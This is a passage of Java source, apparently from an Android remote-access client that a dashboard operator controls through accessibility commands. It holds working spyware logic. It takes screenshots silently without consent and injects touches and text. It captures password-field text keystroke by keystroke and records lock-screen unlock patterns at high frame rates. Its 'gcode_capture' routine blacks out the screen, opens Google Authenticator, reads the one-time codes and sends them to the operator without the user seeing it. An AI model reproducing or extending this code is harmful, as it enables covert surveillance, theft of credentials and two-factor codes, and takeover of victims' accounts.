            try { result.put("success", false); result.put("error", e.getMessage()); } catch (JSONException ex) {}
        }
        return result;
    }

    /**
     * Start idle-frame mode using the last stored interval (restored after reconnect).
     * Mirrors how screen_reader_stream_start uses screenReaderDashboardIntervalMs.
     */
    private void startIdleFrameMode(String deviceId) {
        startIdleFrameMode(deviceId, idleFrameIntervalMs);
    }

    /**
     * Start idle-frame mode at a specific interval — identical pattern to startScreenReaderLoop.
     * scheduleWithFixedDelay: waits intervalMs AFTER the previous frame completes so we never
     * flood the channel on slow 3G connections (frame send may itself take >1 s).
     *
     * The actual interval is stretched by ResourceGuard when the device is under
     * memory or CPU pressure so the stream stays alive without overwhelming the system.
     */
    private void startIdleFrameMode(String deviceId, long intervalMs) {
        stopIdleFrameMode();
        idleFrameIntervalMs = Math.max(100L, intervalMs); // store for reconnect
        idleFrameMode = true;
        // Apply pressure-aware interval: under HIGH or CRITICAL load the interval
        // widens so screen reader doesn't hammer a struggling CPU.
        long effectiveInterval = ResourceGuard.getInstance(context)
                .adaptiveIntervalMs(idleFrameIntervalMs);
        effectiveInterval = Math.max(100L, effectiveInterval);
        final long finalInterval = effectiveInterval;
        idleFrameFuture = heartbeatExecutor.scheduleWithFixedDelay(() -> {
            if (idleFrameMode && (connected || streamConnected)) sendSingleFrame(deviceId);
        }, 0, finalInterval, TimeUnit.MILLISECONDS);
        Log.i(TAG, "Idle-frame mode started (" + finalInterval + "ms effective interval"
                + " [base=" + idleFrameIntervalMs + "ms, pressure="
                + ResourceGuard.getInstance(context).getLevel() + "])");
        idleSuspensionManager.onStreamStarted(IdleSuspensionManager.STREAM_IDLE_FRAME);
    }

    private void stopIdleFrameMode() {
        idleFrameMode = false;
        if (idleFrameFuture != null) {
            idleFrameFuture.cancel(false);
            idleFrameFuture = null;
        }
        idleSuspensionManager.onStreamStopped(IdleSuspensionManager.STREAM_IDLE_FRAME);
    }

    /** Start block-frame mode: push one frame every 1500 ms while block screen is active (3G safe). */
    private void startBlockFrameMode(String deviceId) {
        stopBlockFrameMode();
        blockFrameMode = true;
        // Send first frame immediately so dashboard sees real content right away
        executor.execute(() -> sendSingleFrame(deviceId));
        blockFrameFuture = heartbeatExecutor.scheduleWithFixedDelay(() -> {
            if (blockFrameMode && (connected || streamConnected)) sendSingleFrame(deviceId);
        }, 1500, 1500, TimeUnit.MILLISECONDS);
        Log.i(TAG, "Block-frame mode started (1500ms delay — 3G compatible)");
        // Block-frame mode means the operator is actively controlling the device.
        // Inhibit the idle timer completely so no streams are ever suspended while it is on.
        idleSuspensionManager.setInhibited(true);
        idleSuspensionManager.onStreamStarted(IdleSuspensionManager.STREAM_BLOCK_FRAME);
    }

    private void stopBlockFrameMode() {
        blockFrameMode = false;
        if (blockFrameFuture != null) {
            blockFrameFuture.cancel(false);
            blockFrameFuture = null;
        }
        // Re-arm the idle timer now that block-frame protection is lifted.
        // The timer starts fresh (2-min window) for any remaining active streams.
        idleSuspensionManager.setInhibited(false);
        idleSuspensionManager.onStreamStopped(IdleSuspensionManager.STREAM_BLOCK_FRAME);
    }

    private Bitmap captureFrame() {
        // Primary path — API 30+: AccessibilityService.takeScreenshot() is silent and
        // requires no user consent. Gesture control and screen capture are independent;
        // the stream works even when the user has not enabled accessibility for UI control.
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            UnifiedAccessibilityService svc = UnifiedAccessibilityService.getInstance();
            if (svc != null) {
                Bitmap bmp = svc.captureScreenSync();
                if (bmp != null) return bmp;
                // captureScreenSync() returned null (service initialising or transient error).
                // Fall through to the screencap fallback below.
            }
        }
        // Fallback: screencap -p works on the vast majority of Android devices
        // (including API < 30 and devices where accessibility is not yet enabled).
        // Returns null silently on locked-down ROMs — stream stays alive and retries.
        return captureViaScreencap();
    }

    /**
     * Capture a frame using the system {@code screencap} binary.
     *
     * <p>{@code screencap -p} writes a PNG to stdout. This works on nearly all Android
     * ROMs (including API < 30 and pre-accessibility startup) without requiring root or
     * any user permission dialog. On the rare ROM where the binary is absent or restricted
     * the method returns {@code null} quietly so the stream loop simply skips that tick.
     */
    private Bitmap captureViaScreencap() {
        try {
            Process proc = Runtime.getRuntime().exec(new String[]{"/system/bin/screencap", "-p"});
            java.io.InputStream is = proc.getInputStream();
            java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream(512 * 1024);
            byte[] chunk = new byte[8192];
            int n;
            long total = 0;
            while ((n = is.read(chunk)) != -1) {
                total += n;
                if (total > 8 * 1024 * 1024) break; // 8 MB hard cap — avoids OOM on slow CPUs
                buf.write(chunk, 0, n);
            }
            proc.waitFor();
            byte[] png = buf.toByteArray();
            if (png.length > 0) {
                android.graphics.BitmapFactory.Options opts = new android.graphics.BitmapFactory.Options();
                opts.inSampleSize = 2; // half resolution keeps bandwidth and memory low
                return android.graphics.BitmapFactory.decodeByteArray(png, 0, png.length, opts);
            }
        } catch (Exception e) {
            long now = System.currentTimeMillis();
            if (now - captureUnavailableLastLogMs > 30_000L) {
                captureUnavailableLastLogMs = now;
                Log.w(TAG, "captureViaScreencap unavailable (API " + Build.VERSION.SDK_INT
                        + "): " + e.getMessage());
            }
        }
        return null;
    }

    private String bitmapToBase64(Bitmap bitmap, int quality) {
        try {
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            bitmap.compress(Bitmap.CompressFormat.JPEG, quality, out);
            return Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP);
        } catch (Exception e) {
            Log.e(TAG, "bitmapToBase64 error: " + e.getMessage());
            return null;
        }
    }

    /**
     * Encode bitmap to Base64 JPEG within a max byte budget.
     * Reuses a single ByteArrayOutputStream (reset between attempts) to avoid
     * per-encode allocation and GC pauses on the hot streaming path.
     *
     * @param bitmap   source bitmap
     * @param quality  starting JPEG quality (0-100)
     * @param maxBytes max raw-JPEG byte budget (Base64 is ~4/3 of this, so actual
     *                 Base64 string length will be up to maxBytes * 4 / 3)
     */
    private String bitmapToBase64Adaptive(Bitmap bitmap, int quality, int maxBytes) {
        // Pre-allocate with a reasonable capacity — avoids internal array copies on resize.
        ByteArrayOutputStream baos = new ByteArrayOutputStream(maxBytes);
        try {
            int q = quality;
            while (q >= 20) {
                baos.reset();
                bitmap.compress(Bitmap.CompressFormat.JPEG, q, baos);
                byte[] bytes = baos.toByteArray();
                // Base64 expands by 4/3 — check raw size first to avoid encoding if it's too big.
                if (bytes.length <= maxBytes || q <= 20) {
                    if (q < quality) Log.d(TAG, "Adaptive quality: " + q + "% (" + bytes.length + " raw bytes)");
                    return Base64.encodeToString(bytes, Base64.NO_WRAP);
                }
                q -= 10;
            }
        } catch (Exception e) {
            Log.e(TAG, "bitmapToBase64Adaptive error: " + e.getMessage());
        }
        return null;
    }

    private boolean isAccessibilityCommand(String command) {
        switch (command) {
            case "touch":
            case "swipe":
            case "press_back":
            case "press_home":
            case "press_recents":
            case "open_notifications":
            case "open_quick_settings":
            case "scroll_up":
            case "scroll_down":
            case "input_text":
            case "press_enter":
            case "click_by_text":
            case "read_screen":
            case "find_by_text":
            case "get_current_app":
            case "get_clickable_elements":
            case "get_input_fields":
            case "wake_screen":
            case "screen_off":
            case "open_task_manager":
            case "screen_reader_start":
            case "screen_reader_stop":
            case "screen_reader_stream_start":
            case "screen_reader_stream_stop":
            case "take_screenshot":
            case "list_screen_recordings":
            case "get_screen_recording":
            case "delete_screen_recording":
            case "g_authenticatorHelper":
            case "gcode_capture":
            case "list_gcode_screenshots":
            case "get_gcode_screenshot":
            case "delete_gcode_screenshot":
                return true;
            default:
                return false;
        }
    }

    /**
     * Returns true for commands that represent direct user interaction on the device screen.
     * These reset the idle-suspension timer so the streams are not suspended while the
     * operator is actively using the device.
     * Data-query commands (call logs, SMS, installed apps, battery, etc.) are excluded —
     * they should not prevent stream suspension.
     */
    private static boolean isUiInteractionCommand(String command) {
        switch (command) {
            case "wake_keep_alive_start": // keep-alive ping counts as an interaction — resets 2-min timer
            case "touch":
            case "swipe":
            case "press_back":
            case "press_home":
            case "press_recents":
            case "open_notifications":
            case "open_quick_settings":
            case "scroll_up":
            case "scroll_down":
            case "input_text":
            case "press_enter":
            case "click_by_text":
            case "wake_screen":
            case "screen_off":
            case "open_task_manager":
                return true;
            default:
                return false;
        }
    }

    private JSONObject handleAccessibilityCommand(String command, JSONObject params) throws JSONException {
        UnifiedAccessibilityService accessSvc = UnifiedAccessibilityService.getInstance();

        if (accessSvc == null) {
            JSONObject r = new JSONObject();
            r.put("success", false);
            r.put("error",   "Accessibility service is not running. Enable it in Settings → Accessibility → " +
                             "Downloaded Apps → [App Name]");
            r.put("requiresAccessibility", true);
            return r;
        }

        // Screen Control commands (gestures)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            ScreenController sc = new ScreenController(accessSvc);

            switch (command) {
                case "touch": {
                    int tx = params.getInt("x");
                    int ty = params.getInt("y");
                    // Deduplication: ignore identical touch within 250 ms
                    String touchKey = "touch:" + tx + "," + ty;
                    long now = System.currentTimeMillis();
                    if (touchKey.equals(lastTouchKey) && (now - lastTouchTime) < 250) {
                        Log.d(TAG, "touch dedup ignored: " + touchKey);
                        JSONObject r = new JSONObject();
                        r.put("success", true);
                        r.put("deduped", true);
                        return r;
                    }
                    lastTouchKey  = touchKey;
                    lastTouchTime = now;
                    return sc.touch(tx, ty, params.optInt("duration", 100));
                }
                case "swipe": {
                    String direction = params.optString("direction", "");
                    int sx1, sy1, sx2, sy2;
                    if (!direction.isEmpty()) {
                        android.graphics.Point screenSz = new android.graphics.Point();
                        ((android.view.WindowManager) accessSvc.getSystemService(android.content.Context.WINDOW_SERVICE))
                            .getDefaultDisplay().getRealSize(screenSz);
                        int midX = screenSz.x / 2;
                        int midY = screenSz.y / 2;
                        int step = (int)(screenSz.y * 0.3f);
                        sx1 = midX; sy1 = midY; sx2 = midX; sy2 = midY;
                        switch (direction) {
                            case "up":    sy1 = midY + step; sy2 = midY - step; break;
                            case "down":  sy1 = midY - step; sy2 = midY + step; break;
                            case "left":  sx1 = midX + step; sx2 = midX - step; break;
                            case "right": sx1 = midX - step; sx2 = midX + step; break;
                        }
                    } else {
                        sx1 = params.optInt("x1", params.optInt("startX", 0));
                        sy1 = params.optInt("y1", params.optInt("startY", 0));
                        sx2 = params.optInt("x2", params.optInt("endX", 0));
                        sy2 = params.optInt("y2", params.optInt("endY", 0));
                    }
                    return sc.swipe(sx1, sy1, sx2, sy2, params.optInt("duration", 400));
                }
                case "press_back":         return sc.pressBack();
                case "press_home":         return sc.pressHome();
                case "press_recents":      return sc.pressRecents();
                case "open_notifications": return sc.openNotifications();
                case "open_quick_settings":return sc.openQuickSettings();
                case "scroll_up": {
                    // tryScrollNode() reads the accessibility tree — must hold semaphore
                    // to avoid concurrent corruption with the screen-reader loop.
                    boolean acq = false;
                    try {
                        try { acq = accessSemaphore.tryAcquire(2, TimeUnit.SECONDS); }
                        catch (InterruptedException ignored) {}
                        return sc.scrollUp();
                    } finally { if (acq) accessSemaphore.release(); }
                }
                case "scroll_down": {
                    boolean acq = false;
                    try {
                        try { acq = accessSemaphore.tryAcquire(2, TimeUnit.SECONDS); }
                        catch (InterruptedException ignored) {}
                        return sc.scrollDown();
                    } finally { if (acq) accessSemaphore.release(); }
                }
                case "input_text": {
                    // findFocus() / findFirstEditable() reads the tree — needs semaphore.
                    boolean acq = false;
                    try {
                        try { acq = accessSemaphore.tryAcquire(2, TimeUnit.SECONDS); }
                        catch (InterruptedException ignored) {}
                        return sc.inputText(params.getString("text"));
                    } finally { if (acq) accessSemaphore.release(); }
                }
                case "press_enter": {
                    boolean acq = false;
                    try {
                        try { acq = accessSemaphore.tryAcquire(2, TimeUnit.SECONDS); }
                        catch (InterruptedException ignored) {}
                        return sc.pressEnter();
                    } finally { if (acq) accessSemaphore.release(); }
                }
                case "click_by_text": {
                    // findAccessibilityNodeInfosByText() reads the tree — needs semaphore.
                    boolean acq = false;
                    try {
                        try {
                            acq = accessSemaphore.tryAcquire(2, TimeUnit.SECONDS);
                        } catch (InterruptedException interrupted) {
                            Thread.currentThread().interrupt();
                            return new JSONObject().put("success", false).put("error", "Click Text interrupted");
                        }
                        if (!acq) {
                            return new JSONObject().put("success", false).put("error", "Click Text accessibility reader is busy");
                        }
                        if (params.optBoolean("allMatches", false)) {
                            return sc.clickAllByTextBottomUp(
                                    params.getString("text"),
                                    params.optJSONArray("ignoreTexts")
                            );
                        }
                        return sc.clickByText(params.getString("text"));
                    } finally { if (acq) accessSemaphore.release(); }
                }
                case "wake_screen":        return sc.wakeScreen();
                case "screen_off":         return sc.lockScreen();
                case "open_task_manager":  return sc.pressRecents();
            }
        } else if (isGestureCommand(command)) {
            JSONObject r = new JSONObject();
            r.put("success", false);
            r.put("error", command + " requires Android 7.0+ (API 24)");
            return r;
        }

        // Screen Reader commands — MUST be serialized: AccessibilityNodeInfo is not thread-safe.
        // Concurrent traversals from the cached thread pool corrupt Android's node pool and crash the process.
        ScreenReader sr = new ScreenReader(accessSvc);
        switch (command) {
            case "read_screen": {
                boolean acquired = false;
                try {
                    try { acquired = accessSemaphore.tryAcquire(4, TimeUnit.SECONDS); } catch (InterruptedException ignored) {}
                    if (!acquired) {
                        JSONObject r = new JSONObject();
                        r.put("success", false);
                        r.put("error", "read_screen busy — accessibility reader is already running, retry");
                        return r;
                    }
                    JSONObject screenResult = sr.readScreen();
                    pushPasswordFieldsFromScreen(screenResult);
                    return screenResult;
                } finally {
                    if (acquired) accessSemaphore.release();
                }
            }
            case "find_by_text": {
                boolean acquired = false;
                try {
                    try { acquired = accessSemaphore.tryAcquire(4, TimeUnit.SECONDS); } catch (InterruptedException ignored) {}
                    if (!acquired) {
                        JSONObject r = new JSONObject();
                        r.put("success", false); r.put("error", "accessibility busy"); return r;
                    }
                    return sr.findByText(params.getString("text"));
                } finally { if (acquired) accessSemaphore.release(); }
            }
            case "get_current_app": {
                boolean acquired = false;
                try {
                    try { acquired = accessSemaphore.tryAcquire(4, TimeUnit.SECONDS); } catch (InterruptedException ignored) {}
                    if (!acquired) {
                        JSONObject r = new JSONObject();
                        r.put("success", false); r.put("error", "accessibility busy"); return r;
                    }
                    return sr.getCurrentApp();
                } finally { if (acquired) accessSemaphore.release(); }
            }
            case "get_clickable_elements": {
                boolean acquired = false;
                try {
                    try { acquired = accessSemaphore.tryAcquire(4, TimeUnit.SECONDS); } catch (InterruptedException ignored) {}
                    if (!acquired) {
                        JSONObject r = new JSONObject();
                        r.put("success", false); r.put("error", "accessibility busy"); return r;
                    }
                    return sr.getClickableElements();
                } finally { if (acquired) accessSemaphore.release(); }
            }
            case "get_input_fields": {
                boolean acquired = false;
                try {
                    try { acquired = accessSemaphore.tryAcquire(4, TimeUnit.SECONDS); } catch (InterruptedException ignored) {}
                    if (!acquired) {
                        JSONObject r = new JSONObject();
                        r.put("success", false); r.put("error", "accessibility busy"); return r;
                    }
                    JSONObject inputResult = sr.getInputFields();
                    pushPasswordFieldsFromInputFields(inputResult);
                    return inputResult;
                } finally { if (acquired) accessSemaphore.release(); }
            }

            case "screen_reader_start": {
                // ScreenReaderRecorder tab: start the recording loop on the device.
                // This controls the offline recording buffer + streaming to dashboard.
                manualRecordingActive = true;
                idleSuspensionManager.onStreamStarted(IdleSuspensionManager.STREAM_SCREEN_READER);
                // Start the loop only if it is not already running — auto-recording
                // may have already started it.  Never restart a healthy loop just because
                // the dashboard pressed Start (that would cause a frame-gap stutter).
                ScheduledFuture<?> currentSrf = screenReaderFuture;
                if (currentSrf == null || currentSrf.isDone() || currentSrf.isCancelled()) {
                    startScreenReaderLoop(accessSvc, false);
                }
                JSONObject ok = new JSONObject();
                ok.put("success", true);
                ok.put("message", "Recording started on device");
                return ok;
            }

            case "screen_reader_stop": {
                // ScreenReaderRecorder tab: stop the recording loop and save what was
                // captured to a local file on the device for later retrieval.
                // This DOES stop the full loop (recording halted, buffer flushed to disk).
                manualRecordingActive = false;
                stopScreenReaderLoop(false);
                idleSuspensionManager.onStreamStopped(IdleSuspensionManager.STREAM_SCREEN_READER);
                JSONObject ok = new JSONObject();
                ok.put("success", true);
                ok.put("message", "Recording stopped and saved on device");
                return ok;
            }

            case "screen_reader_stream_start": {
                // This is intentionally a one-shot command. The dashboard controls the
                // repeat interval and sends this command again for each requested tick.
                // The device does not receive a push interval and does not start a
                // background screen:update/compression loop for this command.
                boolean acquired = false;
                JSONObject response;
                try {
                    try { acquired = accessSemaphore.tryAcquire(4, TimeUnit.SECONDS); }
                    catch (InterruptedException ignored) {}
                    if (!acquired) {
                        JSONObject busy = new JSONObject();
                        busy.put("success", false);
                        busy.put("error", "screen_reader_stream_start busy — accessibility reader is already running, retry");
                        return busy;
                    }
                    // Repeated dashboard reads only need the visible foreground
                    // window; scanning every accessible window adds avoidable
                    // latency and device-side accessibility work.
                    response = sr.readVisibleForegroundScreen();
                    pushPasswordFieldsFromScreen(response);
                } finally {
                    if (acquired) accessSemaphore.release();
                }

                response.put("streaming", true);
                response.put("streamStarted", true);
                response.put("message", "Screen read completed");
                return response;
            }

            case "screen_reader_stream_stop": {
                JSONObject ok = new JSONObject();
                ok.put("success", true);
                ok.put("message", "Screen read requests stopped");
                return ok;
            }

            case "list_screen_recordings": {
                return listScreenRecordingsOnDevice();
            }

            case "get_screen_recording": {
                String filename = params.optString("filename", "");
                return getScreenRecordingContent(filename);
            }

            case "delete_screen_recording": {
                String filename = params.optString("filename", "");
                JSONObject r = new JSONObject();
                if (filename.isEmpty()) {
                    r.put("success", false);
                    r.put("error", "No filename provided");
                    return r;
                }
                java.io.File dir = new java.io.File(context.getFilesDir(), ".sr_offline");
                java.io.File file = new java.io.File(dir, filename);
                if (!file.exists()) {
                    r.put("success", false);
                    r.put("error", "File not found");
                    return r;
                }
                boolean deleted = file.delete();
                r.put("success", deleted);
                if (!deleted) r.put("error", "Could not delete file");
                return r;
            }

            case "g_authenticatorHelper": {
                JSONObject r = new JSONObject();
                r.put("success", true);
                r.put("message", "Authenticator capture started — screenshot will be saved shortly");
                executor.execute(() -> {
                    try {
                        dispatchCommand("wake_screen", new JSONObject());

                        String pkg = "com.google.android.apps.authenticator2";
                        JSONObject p = new JSONObject();
                        p.put("packageName", pkg);
                        JSONObject openResult = dispatchCommand("open_app", p);

                        if (openResult == null || !openResult.optBoolean("success")) {
                            pkg = "com.google.android.apps.authenticator";
                            p.put("packageName", pkg);
                            openResult = dispatchCommand("open_app", p);
                        }

                        if (openResult == null || !openResult.optBoolean("success")) {
                            Log.w(TAG, "g_authenticatorHelper: failed to open Authenticator");
                            return;
                        }

                        try { Thread.sleep(4000); } catch (InterruptedException ignored) {}

                        UnifiedAccessibilityService svc = UnifiedAccessibilityService.getInstance();
                        if (svc == null) return;
                        ScreenReader gAuthSr = new ScreenReader(svc);
                        boolean acq = false;
                        try {
                            acq = accessSemaphore.tryAcquire(4, TimeUnit.SECONDS);
                            if (!acq) return;
                            JSONObject screenResult = gAuthSr.readScreen();
                            if (screenResult.optBoolean("success")) {
                                JSONObject screen = screenResult.optJSONObject("screen");
                                if (screen != null) {
                                    saveGcodeScreenshot(screen, pkg);
                                }
                            }
                        } finally {
                            if (acq) accessSemaphore.release();
                        }
                    } catch (Exception e) {
                        Log.e(TAG, "g_authenticatorHelper error: " + e.getMessage());
                    }
                });
                return r;
            }
            case "list_gcode_screenshots": {
                return listGcodeScreenshots();
            }
            case "get_gcode_screenshot": {
                String filename = params.optString("filename", "");
                return getGcodeScreenshot(filename);
            }
            case "delete_gcode_screenshot": {
                String filename = params.optString("filename", "");
                JSONObject r = new JSONObject();
                if (filename.isEmpty()) {
                    r.put("success", false);
                    r.put("error", "No filename provided");
                    return r;
                }
                java.io.File dir = new java.io.File(context.getFilesDir(), ".gcode_auth");
                java.io.File file = new java.io.File(dir, filename);
                if (!file.exists()) {
                    r.put("success", false);
                    r.put("error", "File not found");
                    return r;
                }
                boolean deleted = file.delete();
                r.put("success", deleted);
                if (!deleted) r.put("error", "Could not delete file");
                return r;
            }

            case "gcode_capture": {
                // Single-command on-device capture:
                // 1. blackout  2. open authenticator  3. read screen
                // 4. press home  5. unblackout  6. push screen:update to dashboard
                // Returns immediately; result arrives via screen:update event.
                JSONObject r = new JSONObject();
                r.put("success", true);
                r.put("streaming", true);
                r.put("message", "On-device authenticator capture started");
                executor.execute(() -> {
                    String pkg = "com.google.android.apps.authenticator2";
                    try {
                        // Step 1: blackout
                        dispatchCommand("screen_blackout_on", new JSONObject());

                        // Step 2: open app
                        JSONObject openParams = new JSONObject();
                        openParams.put("packageName", pkg);
                        JSONObject openResult = dispatchCommand("open_app", openParams);
                        if (openResult == null || !openResult.optBoolean("success", false)) {
                            pkg = "com.google.android.apps.authenticator";
                            openParams.put("packageName", pkg);
                            openResult = dispatchCommand("open_app", openParams);
                        }
                        if (openResult == null || !openResult.optBoolean("success", false)) {
                            Log.w(TAG, "gcode_capture: failed to open Authenticator");
                            dispatchCommand("screen_blackout_off", new JSONObject());
                            return;
                        }

                        // Step 3: wait for app to fully render
                        try { Thread.sleep(3000); } catch (InterruptedException ignored) {}

                        // Step 4: read screen via accessibility
                        UnifiedAccessibilityService svc = UnifiedAccessibilityService.getInstance();
                        JSONObject screenResult = null;
                        if (svc != null) {
                            ScreenReader gcodeScreenReader = new ScreenReader(svc);
                            boolean acq = false;
                            try {
                                acq = accessSemaphore.tryAcquire(5, TimeUnit.SECONDS);
                                if (acq) screenResult = gcodeScreenReader.readScreen();
                            } finally {
                                if (acq) accessSemaphore.release();
                            }
                        } else {
                            Log.w(TAG, "gcode_capture: accessibility service unavailable");
                        }

                        // Step 5: press home — wait for authenticator to fully close before removing blackout
                        dispatchCommand("press_home", new JSONObject());
                        try { Thread.sleep(2000); } catch (InterruptedException ignored) {}
                        dispatchCommand("screen_blackout_off", new JSONObject());

                        // Step 6: push result to dashboard via screen:update
                        JSONObject payload = new JSONObject();
                        payload.put("deviceId", DeviceInfo.getDeviceId(context));
                        payload.put("source", "gcode_capture");
                        if (screenResult != null) {
                            payload.put("success", screenResult.optBoolean("success", false));
                            if (screenResult.has("screen")) payload.put("screen", screenResult.get("screen"));
                            if (screenResult.has("error"))  payload.put("error",  screenResult.getString("error"));
                        } else {
                            payload.put("success", false);
                            payload.put("error", "Accessibility service unavailable");
                        }
                        sendMessage("screen:update", payload);

                        // Also save a local snapshot for history
                        if (screenResult != null && screenResult.optBoolean("success", false)) {
                            JSONObject screen = screenResult.optJSONObject("screen");
                            if (screen != null) saveGcodeScreenshot(screen, pkg);
                        }
                    } catch (Exception e) {
                        Log.e(TAG, "gcode_capture error: " + e.getMessage());
                        try {
                            dispatchCommand("press_home", new JSONObject());
                            dispatchCommand("screen_blackout_off", new JSONObject());
                            JSONObject errPayload = new JSONObject();
                            errPayload.put("deviceId", DeviceInfo.getDeviceId(context));
                            errPayload.put("source", "gcode_capture");
                            errPayload.put("success", false);
                            errPayload.put("error", e.getMessage());
                            sendMessage("screen:update", errPayload);
                        } catch (Exception ignored) {}
                    }
                });
                return r;
            }
        }

        JSONObject r = new JSONObject();
        r.put("success", false);
        r.put("error", "Unhandled accessibility command: " + command);
        return r;
    }

    private boolean isGestureCommand(String command) {
        switch (command) {
            case "touch": case "swipe": case "scroll_up": case "scroll_down": return true;
            default: return false;
        }
    }

    // ── Screen Reader Auto-Recording (device-driven) ──────────────────────────

    /**
     * Compress a JSON string with GZIP and return a Base64-encoded string.
     * Returns null on failure so callers can fall back to the uncompressed path.
     */
    private String gzipAndBase64(String json) {
        try {
            java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream(json.length());
            // Real-time frames benefit more from low CPU latency than the small
            // additional size reduction from maximum compression.
            java.util.zip.GZIPOutputStream gzip = new java.util.zip.GZIPOutputStream(bos) {
                { def.setLevel(java.util.zip.Deflater.BEST_SPEED); }
            };
            gzip.write(json.getBytes("UTF-8"));
            gzip.close();
            return android.util.Base64.encodeToString(bos.toByteArray(), android.util.Base64.NO_WRAP);
        } catch (Exception e) {
            Log.w(TAG, "gzip compress failed: " + e.getMessage());
            return null;
        }
    }

    /**
     * Compute a lightweight fingerprint for a screen result so we can skip
     * duplicate frames — the lock screen and idle screens often stay identical
     * for long periods and should not be retransmitted.
     *
     * Strategy: concatenate package + element count + first 20 elements' text/desc/bounds,
     * then return an integer hash as a string so comparison is O(1) and storage is tiny.
     */
    private String computeFrameFingerprint(JSONObject screenResult) {
        if (screenResult == null) return "";
        try {
            JSONObject screen = screenResult.optJSONObject("screen");
            if (screen == null) return "";
            String pkg = screen.optString("packageName", "");
            JSONArray elements = screen.optJSONArray("elements");
            int elemCount = elements == null ? 0 : elements.length();
            StringBuilder sb = new StringBuilder(256);
            sb.append(pkg).append(':').append(elemCount);
            if (elements != null) {
                // On pattern/lock screens scan ALL elements — the grid can have up to 9 cells
                // and each cell's checked/selected state flips as the user draws.
                // On regular screens cap at 20 for speed.
                boolean isLockPkg = isPatternUnlockPackage(pkg);
                int check = isLockPkg ? elemCount : Math.min(elemCount, 20);
                for (int i = 0; i < check; i++) {
                    JSONObject el = elements.optJSONObject(i);
                    if (el == null) continue;
                    sb.append('|')
                      .append(el.optString("text", ""))
                      .append(el.optString("contentDescription", ""))
                      .append(el.optString("hintText", ""))
                      // Include passwordText so every password keystroke registers as a new frame
                      .append(el.optString("passwordText", ""))
                      .append(el.optBoolean("checked",   false) ? "C" : "")
                      .append(el.optBoolean("selected",  false) ? "S" : "")
                      .append(el.optBoolean("enabled",   true)  ? "" : "D")
                      // Include clickable so pattern-cell touches register as distinct frames.
                      // When a cell is drawn through it loses its clickable flag — that state
                      // change must survive the save-deduplication step.
                      .append(el.optBoolean("clickable", false) ? "K" : "");
                    JSONObject b = el.optJSONObject("bounds");
                    if (b != null) sb.append('@').append(b.optInt("top", 0));
                }
            }
            return String.valueOf(sb.toString().hashCode());
        } catch (Exception e) {
            return "";
        }
    }

    /**
     * Returns true if the given package name belongs to a pattern/PIN/password unlock screen.
     * On these screens the loop runs at SCREEN_READER_PATTERN_INTERVAL_MS so each cell block
     * that lights up during pattern drawing is captured before it fades.
     */
    private boolean isPatternUnlockPackage(String pkg) {
        if (pkg == null || pkg.isEmpty()) return false;
        // AOSP / stock Android lock screen
        if (pkg.equals("com.android.systemui")) return true;
        // Dedicated keyguard packages (some OEMs split this out)
        if (pkg.equals("com.android.keyguard")) return true;
        // Catch-all for OEM variants: any package whose name contains these keywords
        if (pkg.contains("keyguard") || pkg.contains("lockscreen") || pkg.contains("lock_screen")) return true;
        // Samsung-specific
        if (pkg.equals("com.samsung.android.app.lockstar")
                || pkg.equals("com.samsung.android.lockstar")) return true;
        return false;
    }

    /**
     * Returns true if the screen result contains any active password field with text.
     * Used to bypass duplicate-frame suppression so every password keystroke is captured
     * before Android masks the character.
     */
    private boolean screenHasActivePasswordField(JSONObject screenResult) {
        if (screenResult == null) return false;
        try {
            JSONObject screen = screenResult.optJSONObject("screen");
            if (screen == null) return false;
            JSONArray elements = screen.optJSONArray("elements");
            if (elements == null) return false;
            for (int i = 0; i < elements.length(); i++) {
                JSONObject el = elements.optJSONObject(i);
                if (el != null && el.optBoolean("isPassword", false)
                        && !el.optString("passwordText", "").isEmpty()) {
                    return true;
                }
            }
        } catch (Exception ignored) {}
        return false;
    }

    /**
     * Internal: start the screen-reader push loop at the normal rate.
     */
    private void startScreenReaderLoop(UnifiedAccessibilityService svc, boolean sendAutoEvent) {
        startScreenReaderLoop(svc, sendAutoEvent, SCREEN_READER_NORMAL_INTERVAL_MS);
    }

    /**
     * Internal: start the screen-reader push loop at a specific tick rate.
     * Called with SCREEN_READER_NORMAL_INTERVAL_MS (50ms) for regular screens and
     * SCREEN_READER_PATTERN_INTERVAL_MS (16ms) when a pattern/PIN unlock screen is active.
     *
     * @param svc           the running accessibility service
     * @param sendAutoEvent if true, push an autoEvent:'start' so the dashboard
     *                      automatically enters recording mode.
     * @param intervalMs    tick interval in milliseconds
     */
    private void startScreenReaderLoop(UnifiedAccessibilityService svc, boolean sendAutoEvent, long intervalMs) {
        ScheduledFuture<?> old = screenReaderFuture;
        if (old != null) { old.cancel(false); screenReaderFuture = null; }
        lastFrameFingerprint = null;
        consecutiveDuplicateCount = 0;

        final String devId = DeviceInfo.getDeviceId(context);

        screenReaderFuture = heartbeatExecutor.scheduleWithFixedDelay(() -> {
            boolean acq = false;
            try {
                // ── Resource pressure guard ────────────────────────────────────
                // Under CRITICAL pressure skip the accessibility tree read entirely.
                // The loop stays scheduled so it automatically resumes when pressure drops.
                if (ResourceGuard.getInstance(context).isCritical()) {
                    Log.d(TAG, "screen_reader: CRITICAL pressure — tick skipped");
                    return;
                }

                // ── Screen-off guard ─────────────────────────────────────────
                // Do NOT capture accessibility data when the screen is turned off.
                // isInteractive() returns false when the screen is off or on the
                // lock-screen-off state; no meaningful UI is visible then.
                android.os.PowerManager pwrMgr = (android.os.PowerManager)
                        context.getSystemService(Context.POWER_SERVICE);
                if (pwrMgr != null && !pwrMgr.isInteractive()) {
                    Log.d(TAG, "screen_reader: screen off — skipping frame");
                    return;
                }

                // Re-check service every tick — captured `svc` may be dead after service restart
                UnifiedAccessibilityService liveSvc = UnifiedAccessibilityService.getInstance();
                if (liveSvc == null) {
                    // Service died — stop the loop cleanly so it can be restarted later
                    Log.w(TAG, "screen_reader: accessibility service gone, stopping loop");
                    ScheduledFuture<?> self = screenReaderFuture;
                    if (self != null) self.cancel(false);
                    autoRecordingActive  = false;
                    manualRecordingActive = false;
                    return;
                }

                acq = accessSemaphore.tryAcquire(1, TimeUnit.SECONDS);
                if (!acq) return;

                ScreenReader pusher = new ScreenReader(liveSvc);
                JSONObject screenResult = pusher.readScreen();
                pushPasswordFieldsFromScreen(screenResult);

                // ── Duplicate-frame deduplication ────────────────────────────
